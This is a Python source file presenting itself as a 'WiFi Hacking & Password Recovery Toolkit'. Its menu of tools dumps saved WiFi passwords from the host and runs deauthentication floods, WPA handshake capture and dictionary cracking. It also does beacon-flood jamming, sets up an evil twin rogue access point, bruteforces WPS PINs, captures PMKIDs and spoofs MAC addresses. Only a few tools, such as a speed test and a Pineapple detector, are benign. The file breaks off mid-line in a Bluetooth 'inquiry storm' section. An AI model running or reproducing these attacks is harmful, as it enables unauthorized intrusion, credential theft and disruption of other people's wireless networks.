#!/usr/bin/env python3
# =========================================================
#  WiFi Hacking & Password Recovery Toolkit v2.0
#  For AUTHORIZED security testing only.
# =========================================================
import os, sys, re, subprocess, platform, socket, time, datetime, threading, shutil, random, struct
from pathlib import Path

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
except ImportError:
    class _C:
        RED=GREEN=YELLOW=BLUE=MAGENTA=CYAN=WHITE=""  # noqa
    class Fore: RED=GREEN=YELLOW=BLUE=MAGENTA=CYAN=WHITE=""
    class Style: RESET_ALL=""; BRIGHT=""; DIM=""; NORMAL=""

R = Fore.RED; G = Fore.GREEN; Y = Fore.YELLOW; B = Fore.BLUE
M = Fore.MAGENTA; C = Fore.CYAN; W = Fore.WHITE; RS = Style.RESET_ALL

OS_NAME = platform.system().lower()
IS_WIN  = OS_NAME == 'windows'
IS_LNX  = OS_NAME == 'linux'
IS_MAC  = OS_NAME == 'darwin'
VERSION = "2.0.0"

OUTPUT_DIR = Path("output"); OUTPUT_DIR.mkdir(exist_ok=True)
LOG_FILE = OUTPUT_DIR / f"wifi_tool_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.log"

def log(msg):
    with open(LOG_FILE, 'a') as f:
        f.write(f"[{datetime.datetime.now().strftime('%H:%M:%S')}] {msg}\n")

def _run(cmd, shell=True, timeout=60, quiet=True):
    """Run a shell command, return stdout (empty string on failure)."""
    try:
        out = subprocess.check_output(cmd, shell=shell, stderr=subprocess.STDOUT, timeout=timeout)
        return out.decode('utf-8', errors='ignore')
    except Exception as e:
        if not quiet:
            print(f"{R}[!] {e}{RS}")
        return ""

def tool_exists(name):
    return shutil.which(name) is not None

def require_linux(tool=None):
    if not IS_LNX:
        print(f"{R}[!] This feature requires Linux.{RS}")
        return False
    if tool and not tool_exists(tool):
        print(f"{R}[!] '{tool}' not found. Install it first (e.g. apt install {tool}).{RS}")
        return False
    return True

def ask(prompt, required=False, default=""):
    v = input(f"{Y}{prompt}{RS}").strip()
    if not v and default:
        return default
    if required and not v:
        print(f"{R}[!] Value required.{RS}")
        return None
    return v

def pause():
    input(f"\n{Y} Press Enter to return to menu...{RS}")

def get_gateway():
    if IS_LNX:
        out = _run("ip route | grep default")
        m = re.search(r'default via (\d+\.\d+\.\d+\.\d+)', out)
        return m.group(1) if m else None
    if IS_WIN:
        out = _run("route print -4")
        m = re.search(r'0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)', out)
        return m.group(1) if m else None
    if IS_MAC:
        out = _run("route -n get default")
        m = re.search(r'gateway:\s+(\d+\.\d+\.\d+\.\d+)', out)
        return m.group(1) if m else None
    return None

# =========================================================
# TOOL 1 — Recover Saved WiFi Passwords
# =========================================================
def recover_wifi_passwords():
    print(f"\n{G}[+] Scanning for saved WiFi credentials...{RS}")
    saved = []

    if IS_WIN:
        out = _run('netsh wlan show profiles')
        profiles = re.findall(r'All User Profile\s*:\s*(.+)', out)
        for i, p in enumerate(profiles, 1):
            p = p.strip()
            detail = _run(f'netsh wlan show profile name="{p}" key=clear')
            m = re.search(r'Key Content\s*:\s*(.+)', detail)
            pwd = m.group(1).strip() if m else "[Open / No Password]"
            saved.append((p, pwd))
            print(f" {G}[{i:02d}]{RS} SSID: {C}{p}{RS} | Pass: {Y}{pwd}{RS}")

    elif IS_LNX:
        nm_path = '/etc/NetworkManager/system-connections/'
        if os.path.isdir(nm_path):
            for f in os.listdir(nm_path):
                try:
                    data = open(os.path.join(nm_path, f)).read()
                    ssid_m = re.search(r'^ssid=(.+)$', data, re.M)
                    psk_m  = re.search(r'^psk=(.+)$', data, re.M)
                    ssid = ssid_m.group(1).strip() if ssid_m else f
                    pwd  = psk_m.group(1).strip() if psk_m else "[Open]"
                    saved.append((ssid, pwd))
                    print(f" {G}[+]{RS} SSID: {C}{ssid}{RS} | Pass: {Y}{pwd}{RS}")
                except PermissionError:
                    print(f" {R}[!]{RS} Permission denied: {f} (run with sudo)")
                except Exception:
                    pass
        else:
            print(f"{R}[!] NetworkManager connections dir not found.{RS}")

    elif IS_MAC:
        out = _run("networksetup -listpreferredwirelessnetworks en0")
        ssids = [l.strip() for l in out.splitlines()
                 if l.strip() and not l.strip().startswith('Preferred')]
        for i, ssid in enumerate(ssids, 1):
            pwd = _run(f'security find-generic-password -wa "{ssid}"', timeout=10).strip()
            if not pwd:
                pwd = "[Not retrievable / Open]"
            saved.append((ssid, pwd))
            print(f" {G}[{i:02d}]{RS} SSID: {C}{ssid}{RS} | Pass: {Y}{pwd}{RS}")

    if not saved:
        print(f"{R}[!] No saved WiFi passwords found.{RS}")
    else:
        print(f"{G}[+] Total {len(saved)} WiFi profiles found.{RS}")
        log(f"recovered {len(saved)} profiles")
    pause()

# =========================================================
# TOOL 2 — Scan Nearby WiFi Networks
# =========================================================
def scan_networks():
    print(f"\n{G}[+] Scanning for nearby WiFi networks...{RS}")
    networks = []

    if IS_WIN:
        out = _run("netsh wlan show networks mode=bssid")
        blocks = out.split("SSID ")
        for blk in blocks[1:]:
            ssid_m = re.match(r'\d+\s*:\s*(.*)', blk)
            ssid = ssid_m.group(1).strip() if ssid_m else "?"
            auth_m = re.search(r'Authentication\s*:\s*(.+)', blk)
            sig_m  = re.search(r'Signal\s*:\s*(\d+)%', blk)
            bssid_m = re.search(r'BSSID\s*:\s*([0-9a-fA-F:]{17})', blk)
            sig = f"{sig_m.group(1)}%" if sig_m else "?"
            networks.append((ssid, bssid_m.group(1) if bssid_m else "-",
                             sig, auth_m.group(1).strip() if auth_m else "?"))
    elif IS_LNX:
        iface = ask("Interface (default wlan0):", default="wlan0")
        out = _run(f"iwlist {iface} scan")
        cells = out.split("Cell ")
        for cell in cells[1:]:
            essid_m = re.search(r'ESSID:"([^"]*)"', cell)
            addr_m  = re.search(r'Address:\s*([0-9A-Fa-f:]{17})', cell)
            sig_m   = re.search(r'Signal level=(-?\d+)\s*dBm', cell)
            enc_m   = re.search(r'Encryption key:(\w+)', cell)
            networks.append((essid_m.group(1) if essid_m else "[hidden]",
                             addr_m.group(1) if addr_m else "-",
                             f"{sig_m.group(1)} dBm" if sig_m else "?",
                             "WEP/WPA" if enc_m and enc_m.group(1) == "on" else "open"))
    elif IS_MAC:
        airport = "/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport"
        out = _run(f"{airport} -s")
        for line in out.splitlines()[1:]:
            parts = line.split()
            if len(parts) >= 3 and re.match(r'^[0-9a-fA-F:]{17}$', parts[1]):
                networks.append((parts[0], parts[1], f"{parts[2]}", "?"))
    else:
        print(f"{R}[!] Unsupported OS.{RS}"); return

    if not networks:
        print(f"{R}[!] No networks found (root/admin may be required).{RS}"); pause(); return

    print(f"\n{W}{'#':<4}{'SSID':<30}{'BSSID':<20}{'Signal':<12}{'Security'}{RS}")
    print(f"{C}{'-'*80}{RS}")
    for i, (ssid, bssid, sig, sec) in enumerate(networks, 1):
        print(f"{G}{i:<4}{RS}{C}{ssid:<30}{RS}{W}{bssid:<20}{sig:<12}{sec}{RS}")
    print(f"\n{G}[+] {len(networks)} networks found.{RS}")
    log(f"scan found {len(networks)} networks")
    pause()

# =========================================================
# TOOL 3 — Deauthentication Attack
# =========================================================
def deauth_attack():
    if not require_linux("aireplay-ng"): pause(); return
    iface = ask("Interface (e.g. wlan0):", required=True)
    bssid = ask("Target BSSID:", required=True)
    if iface is None or bssid is None: return
    client = ask("Client MAC (blank = broadcast):")
    count  = ask("Packets (default 0 = endless):", default="0")
    count = count if count.isdigit() else "0"

    check = _run(f"iwconfig {iface} 2>&1 | grep Mode")
    if "Monitor" not in check:
        print(f"{Y}[!] Interface not in monitor mode. Attempting to enable...{RS}")
        _run(f"ip link set {iface} down && iwconfig {iface} mode monitor && ip link set {iface} up")

    cmd = (f"aireplay-ng -0 {count} -a {bssid}" +
           (f" -c {client}" if client else "") + f" {iface}")
    print(f"{G}[+] CMD: {C}{cmd}{RS}")
    print(f"{Y}[*] Press Ctrl+C to stop.{RS}")
    try:
        subprocess.run(cmd, shell=True)
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Attack stopped.{RS}")
    log(f"deauth vs {bssid}")
    pause()

# =========================================================
# TOOL 4 — WPA/WPA2 Handshake Capture
# =========================================================
def handshake_capture():
    if not require_linux("airodump-ng"): pause(); return
    iface = ask("Interface (default wlan0):", default="wlan0")
    target = ask("Target BSSID:", required=True)
    if target is None: return
    channel = ask("Channel (blank = hop all):")
    outfile = OUTPUT_DIR / f"handshake_{datetime.datetime.now().strftime('%H%M%S')}"

    if "Monitor" not in _run(f"iwconfig {iface} 2>&1 | grep Mode"):
        print(f"{Y}[!] Enabling monitor mode on {iface}...{RS}")
        _run(f"airmon-ng check kill >/dev/null 2>&1; ip link set {iface} down; "
             f"iwconfig {iface} mode monitor; ip link set {iface} up")

    cmd = ["airodump-ng", "--bssid", target, "-w", str(outfile)]
    if channel.isdigit():
        cmd += ["-c", channel]
    cmd.append(iface)

    print(f"{G}[+] Running: {' '.join(cmd)}{RS}")
    print(f"{Y}[*] Capturing for 60s — deauth a client to force a handshake (Tool 3).{RS}")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(60)
        proc.terminate(); proc.wait()
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Capture stopped.{RS}")

    caps = list(OUTPUT_DIR.glob("handshake_*.cap"))
    if caps:
        latest = max(caps, key=os.path.getmtime)
        print(f"{G}[+] Capture saved: {W}{latest}{RS}")
        print(f"{C}[*] Verify handshake: aircrack-ng {latest}{RS}")
    else:
        print(f"{R}[!] No capture file found.{RS}")
    log(f"handshake capture vs {target}")
    pause()

# =========================================================
# TOOL 5 — WPA/WPA2 Dictionary Attack
# =========================================================
def dictionary_attack():
    if not require_linux("aircrack-ng"): pause(); return
    target = ask("Target BSSID:", required=True)
    if target is None: return
    capfile = ask("Capture file path (e.g. output/handshake_*.cap):", required=True)
    if capfile is None: return
    wordlist = ask("Wordlist path (e.g. /usr/share/wordlists/rockyou.txt):", required=True)
    if wordlist is None: return
    if not os.path.exists(wordlist):
        print(f"{R}[!] Wordlist not found!{RS}"); return
    if not os.path.exists(capfile):
        print(f"{R}[!] Capture file not found!{RS}"); return

    print(f"{G}[+] Cracking {target} using {wordlist}...{RS}")
    subprocess.run(["aircrack-ng", "-a", "2", "-w", wordlist, "-b", target, capfile])
    log(f"dict attack vs {target}")
    pause()

# =========================================================
# TOOL 6 — WiFi Jamming (Beacon Flood)
# =========================================================
def beacon_flood():
    if not require_linux(): pause(); return
    iface = ask("Interface (e.g. wlan0mon):", required=True)
    if iface is None: return

    # mdk4 / mdk3 beacon flood (random SSIDs, all channels)
    if tool_exists("mdk4"):
        cmd = f"mdk4 {iface} b -f s -s 1000 -c 1,6,11"
    elif tool_exists("mdk3"):
        cmd = f"mdk3 {iface} b -f -s 1000 -c 1,6,11"
    else:
        print(f"{R}[!] Install mdk4/mdk3: apt install mdk4{RS}")
        alt = ask("Fall back to continuous deauth jam? (y/N):")
        if alt and alt.lower() == 'y':
            bssid = ask("Target BSSID:", required=True)
            if bssid is None: return
            cmd = f"aireplay-ng -0 0 -a {bssid} {iface}"
        else:
            return

    print(f"{G}[+] CMD: {C}{cmd}{RS}")
    print(f"{Y}[*] Jamming. Ctrl+C to stop.{RS}")
    try:
        subprocess.run(cmd, shell=True)
    except KeyboardInterrupt:
        print(f"\n{Y}[+] Jamming stopped.{RS}")
    log("beacon flood")
    pause()

# =========================================================
# TOOL 7 — Evil Twin Access Point
# =========================================================
def evil_twin():
    if not require_linux("hostapd"): pause(); return
    if not tool_exists("dnsmasq"):
        print(f"{R}[!] dnsmasq not found. apt install dnsmasq{RS}"); pause(); return

    iface = ask("Wireless interface (e.g. wlan0):", required=True)
    if iface is None: return
    ssid  = ask("Rogue SSID name:", required=True)
    if ssid is None: return
    channel = ask("Channel (default 6):", default="6")
    internet_iface = ask("Internet-facing interface (e.g. eth0, blank = isolated AP):")
    if IS_LNX and os.geteuid() != 0:
        print(f"{R}[!] Root required. Re-run with sudo.{RS}"); pause(); return

    conf = OUTPUT_DIR / "hostapd.conf"
    conf.write_text(f"""interface={iface}
driver=nl80211
ssid={ssid}
channel={channel}
hw_mode=g
auth_algs=1
""")

    dnsmasq_conf = OUTPUT_DIR / "dnsmasq.conf"
    dnsmasq_conf.write_text(f"""interface={iface}
dhcp-range=192.168.87.2,192.168.87.30,255.255.255.0,12h
dhcp-option=3,192.168.87.1
dhcp-option=6,192.168.87.1
no-resolv
log-queries
""")

    print(f"{G}[+] Configs written to {OUTPUT_DIR}/{RS}")
    print(f"{C}[*] Stopping conflicting services...{RS}")
    _run("systemctl stop NetworkManager hostapd dnsmasq 2>/dev/null")
    _run(f"ip link set {iface} up && ip addr add 192.168.87.1/24 dev {iface}")
    _run("sysctl -w net.ipv4.ip_forward=1 >/dev/null")

    if internet_iface:
        _run(f"iptables -t nat -A POSTROUTING -o {internet_iface} -j MASQUERADE")
        _run(f"iptables -A FORWARD -i {iface} -o {internet_iface} -j ACCEPT")
        _run(f"iptables -A FORWARD -i {internet_iface} -o {iface} -m state --state RELATED,ESTABLISHED -j ACCEPT")
        print(f"{G}[+] NAT enabled via {internet_iface}.{RS}")

    print(f"{G}[+] Launching AP '{ssid}' on channel {channel}...{RS}")
    print(f"{Y}[*] Ctrl+C to tear down.{RS}")
    try:
        hostapd = subprocess.Popen(["hostapd", str(conf)],
                                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        dnsmasq = subprocess.Popen(["dnsmasq", "-C", str(dnsmasq_conf), "-d"],
                                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        hostapd.wait()
    except KeyboardInterrupt:
        pass
    finally:
        _run("killall dnsmasq hostapd 2>/dev/null")
        if internet_iface:
            _run(f"iptables -t nat -D POSTROUTING -o {internet_iface} -j MASQUERADE")
        print(f"{Y}[+] AP torn down.{RS}")
    log(f"evil twin '{ssid}'")
    pause()

# =========================================================
# TOOL 8 — Signal Strength Monitor
# =========================================================
def signal_monitor():
    print(f"{G}[+] Monitoring current connection signal (Ctrl+C to stop)...{RS}")
    def read_signal():
        if IS_WIN:
            out = _run("netsh wlan show interfaces")
            m = re.search(r'Signal\s*:\s*(\d+)%', out)
            return (f"{m.group(1)}%" if m else "?"), None
        if IS_LNX:
            out = _run("iwconfig 2>/dev/null || iw dev wlan0 link")
            m = re.search(r'Signal level[:=\s]+(-?\d+)\s*dBm', out)
            link_m = re.search(r'Connected to\s+([0-9a-fA-F:]{17})', out)
            return (f"{m.group(1)} dBm" if m else "?"), (link_m.group(1) if link_m else None)
        if IS_MAC:
            out = _run("/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -I")
            m = re.search(r'agrCtlRSSI:\s*(-?\d+)', out)
            return (f"{m.group(1)} dBm" if m else "?"), None
        return "?", None

    try:
        while True:
            sig, bssid = read_signal()
            ts = datetime.datetime.now().strftime("%H:%M:%S")
            bar = "#" * max(1, min(30, (int(re.sub(r'\D', '', sig) or 0) // 3)))
            print(f" {W}{ts}{RS} | Signal: {C}{sig}{RS} | BSSID: {B}{bssid or '-'}{RS} | {G}{bar}{RS}")
            log(f"signal {sig}")
            time.sleep(2)
    except KeyboardInterrupt:
        print(f"\n{Y}[+] Monitor stopped.{RS}")
    pause()

# =========================================================
# TOOL 9 — MAC Address Changer
# =========================================================
def mac_changer():
    if IS_WIN:
        print(f"{R}[!] On Windows, set MAC via Device Manager > NIC > Advanced > Network Address,"
              f" or use Tools like Technitium. Not automated here.{RS}"); pause(); return

    iface = ask("Interface (e.g. wlan0):", required=True)
    if iface is None: return

    if IS_LNX:
        current = re.search(r'ether\s+([0-9a-f:]{17})', _run(f"ip link show {iface}"))
        current = current.group(1) if current else "?"
    else:
        current = re.search(r'ether\s+([0-9a-f:]{17})', _run(f"ifconfig {iface}"))
        current = current.group(1) if current else "?"
    print(f"{C}[*] Current MAC: {W}{current}{RS}")

    choice = ask("Random MAC? (y/N — blank to enter manually):")
    if choice and choice.lower() == 'y':
        new_mac = "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.getrandbits(8) for _ in range(5))
    else:
        new_mac = ask("New MAC (e.g. 00:11:22:33:44:55):", required=True)
        if new_mac is None: return
        if not re.match(r'^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$', new_mac):
            print(f"{R}[!] Invalid MAC format.{RS}"); pause(); return

    if tool_exists("macchanger") and choice and choice.lower() == 'y':
        cmds = [f"ip link set {iface} down", f"macchanger -r {iface}", f"ip link set {iface} up"]
    elif IS_LNX:
        cmds = [f"ip link set {iface} down", f"ip link set {iface} address {new_mac}",
                f"ip link set {iface} up"]
    else:
        cmds = [f"ifconfig {iface} ether {new_mac}"]

    if IS_LNX and os.geteuid() != 0:
        print(f"{R}[!] Root required.{RS}"); pause(); return
    for c in cmds:
        _run(c, quiet=False)
    verify = re.search(r'ether\s+([0-9a-f:]{17})', _run(f"ip link show {iface}" if IS_LNX else f"ifconfig {iface}"))
    got = verify.group(1) if verify else "?"
    print(f"{G}[+] MAC is now: {W}{got}{RS}" if got == new_mac.lower()
          else f"{R}[!] Change may have failed. MAC: {got}{RS}")
    pause()

# =========================================================
# TOOL 10 — WiFi Channel Scanner
# =========================================================
def channel_scanner():
    print(f"{G}[+] Scanning channel utilization...{RS}")
    counts = {}
    if IS_LNX and tool_exists("iwlist"):
        iface = ask("Interface (default wlan0):", default="wlan0")
        out = _run(f"iwlist {iface} scan")
        freqs = re.findall(r'Frequency:(\d+)\.\d+ GHz', out)
        for f in freqs:
            ch = {2412:1,2417:2,2422:3,2427:4,2432:5,2437:6,2442:7,2447:8,2452:9,
                  2457:10,2462:11,2467:12,2472:13,5180:36,5200:40,5220:44,5240:48,
                  5500:100,5520:104,5540:108,5560:112,5580:116,5660:132,5680:136,5700:140}.get(int(f), int(f))
            counts[ch] = counts.get(ch, 0) + 1
    elif IS_WIN:
        out = _run("netsh wlan show networks mode=bssid")
        chans = re.findall(r'Channel\s*:\s*(\d+)', out)
        for ch in chans:
            counts[int(ch)] = counts.get(int(ch), 0) + 1
    else:
        print(f"{R}[!] Channel scan unsupported on this OS (use Tool 2 / airodump-ng).{RS}"); pause(); return

    if not counts:
        print(f"{R}[!] No channels detected.{RS}"); pause(); return

    print(f"\n{W}{'Channel':<10}{'APs':<8}{'Load'}{RS}")
    busiest, maxc = 0, max(counts.values())
    for ch, n in sorted(counts.items()):
        bar = "#" * int(n / maxc * 40)
        print(f"{C}{ch:<10}{RS}{n:<8}{G}{bar}{RS}")
        if n > counts.get(busiest, 0):
            busiest = ch
    best = [c for c in range(1, 12) if c not in counts] or \
           sorted(counts, key=lambda c: counts[c])
    print(f"\n{G}[+] Busiest channel: {W}{busiest}{RS} | {G}Suggested 2.4GHz channel: {W}{best[0] if isinstance(best[0], int) else best[0]}{RS}")
    log(f"channel scan busiest={busiest}")
    pause()

# =========================================================
# TOOL 11 — Connected Devices Scanner
# =========================================================
def connected_devices():
    gw = get_gateway()
    if not gw:
        print(f"{R}[!] Could not determine gateway.{RS}"); pause(); return
    subnet = ".".join(gw.split(".")[:3]) + ".0/24"
    print(f"{C}[*] Gateway: {W}{gw}{RS} | Scanning {W}{subnet}{RS}")

    hosts = {}
    # if tool_exists("arp-scan"):
    #     out = _run(f"sudo arp-scan --localnet" if os.geteuid() else f"arp-scan --localnet")
    # Had to change the two above lines of code to 5 lines below because of host os
    if tool_exists("arp-scan"):
        if IS_LNX and os.geteuid() == 0:
            out = _run("arp-scan --localnet")          # root: no sudo needed
        elif IS_LNX:
            out = _run("sudo arp-scan --localnet")
        else:
            out = _run("arp-scan --localnet")
        for m in re.finditer(r'(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:]{17})(?:\s+(.*))?', out):
            hosts[m.group(1)] = (m.group(2), (m.group(3) or "").strip())
    elif tool_exists("nmap"):
        out = _run(f"nmap -sn {subnet}", timeout=120)
        cur_ip, cur_mac = None, "-"
        for line in out.splitlines():
            ip_m = re.search(r'Nmap scan report for (\d+\.\d+\.\d+\.\d+)', line)
            if ip_m:
                if cur_ip: hosts[cur_ip] = (cur_mac, "")
                cur_ip, cur_mac = ip_m.group(1), "-"
            mac_m = re.search(r'MAC Address:\s*([0-9A-Fa-f:]{17})(?:\s+\((.*?)\))?', line)
            if mac_m:
                cur_mac = mac_m.group(1)
                if cur_ip: hosts[cur_ip] = (cur_mac, (mac_m.group(2) or "").strip())
        if cur_ip: hosts[cur_ip] = (cur_mac, "")
    else:
        print(f"{Y}[!] Installing fallback: using ARP table after ping sweep.{RS}")
        _run(f"for i in $(seq 1 254); do ping -c1 -W1 {subnet.rsplit('.',1)[0]}.$i & done; wait", timeout=90)
        out = _run("arp -a" if not IS_LNX else "ip neigh")
        for m in re.finditer(r'(\d+\.\d+\.\d+\.\d+).{0,60}?([0-9a-fA-F:]{14,17})', out):
            hosts[m.group(1)] = (m.group(2), "")

    print(f"\n{W}{'IP':<16}{'MAC':<20}{'Vendor/Host'}{RS}")
    print(f"{C}{'-'*60}{RS}")
    for ip, (mac, vendor) in sorted(hosts.items(), key=lambda x: tuple(int(i) for i in x[0].split('.'))):
        print(f"{G}{ip:<16}{RS}{B}{mac:<20}{RS}{W}{vendor}{RS}")
    print(f"\n{G}[+] {len(hosts)} devices found.{RS}")
    log(f"device scan: {len(hosts)} hosts")
    pause()

# =========================================================
# TOOL 12 — WiFi Pineapple Basic Scan
# =========================================================
def pineapple_scan():
    print(f"{G}[+] Scanning for WiFi Pineapple (rogue AP) indicators...{RS}")
    # Pineapple defaults: mgmt AP SSID 'Pineapple' variants, IP 172.16.42.1, ports 1471(HTTPS)/80
    targets = [
        ("172.16.42.1", [80, 1471, 22, 1337]),
        ("172.16.42.42", [80, 1471]),
    ]
    found = False
    for ip, ports in targets:
        for port in ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                if s.connect_ex((ip, port)) == 0:
                    print(f" {G}[+]{RS} {W}{ip}:{port}{RS} OPEN — Pineapple indicator!")
                    found = True
                s.close()
            except Exception:
                pass

    # Scan for suspicious Pineapple SSIDs on Windows
    if IS_WIN:
        out = _run("netsh wlan show networks")
        for m in re.finditer(r'SSID \d+\s*:\s*(.+)', out):
            ssid = m.group(1).strip()
            if re.search(r'pineapple|mana|eviltwin', ssid, re.I):
                print(f" {Y}[!]{RS} Suspicious SSID: {R}{ssid}{RS}")
                found = True

    # Check ARP for gateway MAC changes (MITM indicator)
    gw = get_gateway()
    if gw:
        print(f"{C}[*] Verify gateway MAC hasn't changed (MITM check):{RS}")
        out = _run("arp -a" if not IS_LNX else "ip neigh show")
        print(out or f"{R}[!] no data{RS}")

    if not found:
        print(f"{G}[+] No Pineapple indicators found on default infrastructure.{RS}")
    log(f"pineapple scan found={found}")
    pause()

# =========================================================
# TOOL 13 — Hidden Network Discovery
# =========================================================
def hidden_discovery():
    if not require_linux("airodump-ng"): pause(); return
    iface = ask("Monitor interface (e.g. wlan0mon):", required=True)
    if iface is None: return
    duration = ask("Capture seconds (default 60):", default="60")
    duration = int(duration) if duration.isdigit() else 60
    outfile = OUTPUT_DIR / f"hidden_{datetime.datetime.now().strftime('%H%M%S')}"

    print(f"{G}[+] Hop-hopping all channels to reveal hidden SSIDs...{RS}")
    proc = subprocess.Popen(["airodump-ng", "-w", str(outfile), iface],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        pass
    proc.terminate(); proc.wait()

    csv_file = Path(str(outfile) + "-01.csv")
    hidden, revealed = [], []
    if csv_file.exists():
        for line in csv_file.read_text(errors='ignore').splitlines():
            parts = line.split(',')
            if len(parts) > 5 and parts[0].strip():
                bssid, pwr = parts[0].strip(), parts[3].strip()
                essid = parts[13].strip() if len(parts) > 13 else ""
                if essid and len(parts) > 14 and parts[14].strip():  # probe reveal
                    revealed.append((bssid, essid))
                elif not essid:
                    hidden.append(bssid)
    for bssid, essid in revealed:
        print(f" {G}[+]{RS} Hidden AP {B}{bssid}{RS} revealed as {C}{essid}{RS} (via probe request)")
    for bssid in hidden:
        print(f" {Y}[?]{RS} Hidden AP {B}{bssid}{RS} — no probe seen yet (keep listening)")
    if not hidden and not revealed:
        print(f"{R}[!] No hidden APs found.{RS}")
    pause()

# =========================================================
# TOOL 14 — WPS PIN Bruteforce
# =========================================================
def wps_attack():
    tool = "reaver" if tool_exists("reaver") else ("bully" if tool_exists("bully") else None)
    if not IS_LNX or not tool:
        print(f"{R}[!] Requires Linux + reaver or bully (apt install reaver).{RS}"); pause(); return
    iface = ask("Monitor interface (e.g. wlan0mon):", required=True)
    if iface is None: return
    bssid = ask("Target BSSID:", required=True)
    if bssid is None: return
    pin = ask("Specific PIN (blank = full bruteforce):")

    if tool == "reaver":
        cmd = f"reaver -i {iface} -b {bssid} -vv" + (f" -p {pin}" if pin else "")
    else:
        cmd = f"bully {iface} -b {bssid} -v 3" + (f" --pin {pin}" if pin else "")
    print(f"{G}[+] CMD: {C}{cmd}{RS}")
    print(f"{Y}[*] This can take hours. Ctrl+C to stop (reaver auto-resumes).{RS}")
    try:
        subprocess.run(cmd, shell=True)
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Stopped. Reaver sessions resume automatically.{RS}")
    log(f"WPS attack {bssid}")
    pause()

# =========================================================
# TOOL 15 — PMKID Attack
# =========================================================
def pmkid_attack():
    if not tool_exists("hcxdumptool"):
        print(f"{R}[!] hcxdumptool required: apt install hcxdumptool hcxtools{RS}"); pause(); return
    iface = ask("Monitor interface (e.g. wlan0mon):", required=True)
    if iface is None: return
    out = OUTPUT_DIR / f"pmkid_{datetime.datetime.now().strftime('%H%M%S')}"

    print(f"{G}[+] Capturing PMKIDs (clientless attack)...{RS}")
    try:
        subprocess.run(["hcxdumptool", "-i", iface, "--enable_status=1",
                        "-o", f"{out}.pcapng", "--filterlist_ap"])
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Capture stopped.{RS}")

    if Path(f"{out}.pcapng").exists():
        subprocess.run(["hcxpcapngtool", "-o", f"{out}.22000", f"{out}.pcapng"])
        if Path(f"{out}.22000").exists():
            print(f"{G}[+] PMKID hashes saved: {W}{out}.22000{RS}")
            print(f"{C}[*] Crack with: hashcat -m 22000 {out}.22000 <wordlist>{RS}")
        else:
            print(f"{R}[!] No PMKIDs captured. Try longer run or different target.{RS}")
    log("pmkid attack")
    pause()

# =========================================================
# TOOL 16 — WiFi Speed & Latency Test
# =========================================================
def speed_test():
    gw = get_gateway()
    print(f"{G}[+] Testing connectivity...{RS}")

    if gw:
        print(f"\n{C}[*] Latency to gateway {gw}:{RS}")
        target = gw
    else:
        target = "8.8.8.8"
    count_cmd = "ping -n 5 " if IS_WIN else "ping -c 5 "
    out = _run(count_cmd + target, timeout=30)
    times = [float(m) for m in re.findall(r'time[=<]([\d.]+)\s*ms', out)]
    loss_m = re.search(r'(\d+(?:\.\d+)?)% packet loss', out)
    if times:
        print(f" {W}Min/Avg/Max:{RS} {min(times):.1f} / {sum(times)/len(times):.1f} / {max(times):.1f} ms")
    else:
        print(f" {R}[!] No ping replies.{RS}")
    if loss_m:
        print(f" {W}Packet loss:{RS} {loss_m.group(1)}%")

    print(f"\n{C}[*] Download speed test (10MB from Cloudflare)...{RS}")
    test_url = "https://speed.cloudflare.com/__down?bytes=10000000"
    try:
        if tool_exists("curl"):
            start = time.time()
            _run(f"curl -s -o /dev/null -w '%{{speed_download}}' \"{test_url}\"", timeout=60)
            raw = _run(f"curl -s -o NUL -w '%{{speed_download}}' \"{test_url}\""
                       if IS_WIN else f"curl -s -o /dev/null -w '%{{speed_download}}' \"{test_url}\"", timeout=60)
            bps = float(re.sub(r'\D', '', raw) or 0)
            mbps = bps / 1e6
            print(f" {G}[+]{RS} Download: {W}{mbps:.2f} Mbps{RS}")
        else:
            import urllib.request
            start = time.time()
            data = urllib.request.urlopen(test_url, timeout=60).read()
            secs = time.time() - start
            print(f" {G}[+]{RS} Download: {W}{len(data)/1e6/secs:.2f} Mbps{RS} ({secs:.1f}s)")
    except Exception as e:
        print(f" {R}[!] Speed test failed: {e}{RS}")
    pause()

# =========================================================
# TOOL 17 — Bluetooth Coexistence Attack
# =========================================================
def bluetooth_coexistence():
    if not require_linux("hcitool"): pause(); return
    print(f"{G}[+] Bluetooth / 2.4GHz Coexistence Analysis{RS}\n")

    print(f"{C}[*] Nearby Bluetooth devices:{RS}")
    out = _run("hcitool scan", timeout=30)
    devices = re.findall(r'([0-9A-F:]{17})\s+(.*)', out)
    for mac, name in devices:
        print(f" {G}[+]{RS} {B}{mac}{RS} | {W}{name.strip()}{RS}")
    if not devices:
        print(f" {Y}[?]{RS} No devices found (is bluetoothd running? discoverable devices nearby?)")

    print(f"\n{C}[*] Coexistence risk analysis (2.4GHz shared spectrum):{RS}")
    risks = [
        ("BT Classic uses 79 channels across 2.400–2.4835 GHz", "HIGH overlap with WiFi 1-11"),
        ("BT Adaptive Frequency Hopping avoids WiFi if co-located", "Modern stacks reduce interference"),
        ("WiFi channel 1 (2412MHz) collides with BT ch 0-17", "Worst pairing"),
        ("WiFi channel 6 (2437MHz) collides with BT ch 22-39", "Moderate"),
        ("WiFi channel 11 (2462MHz) collides with BT ch 45-78", "Worst pairing"),
        ("BLE advertising ch 37/38/39 sit at 2402/2426/2480 MHz", "Designed to dodge WiFi ch 1/6/11"),
    ]
    for a, b in risks:
        print(f" {Y}[!]{RS} {a:<58} {M}{b}{RS}")

    print(f"\n{C}[*] Active interference test (sends BT inquiry storm):{RS}")
    if ask("Run inquiry storm against coexistence? (y/N):") and (ask("") or True):
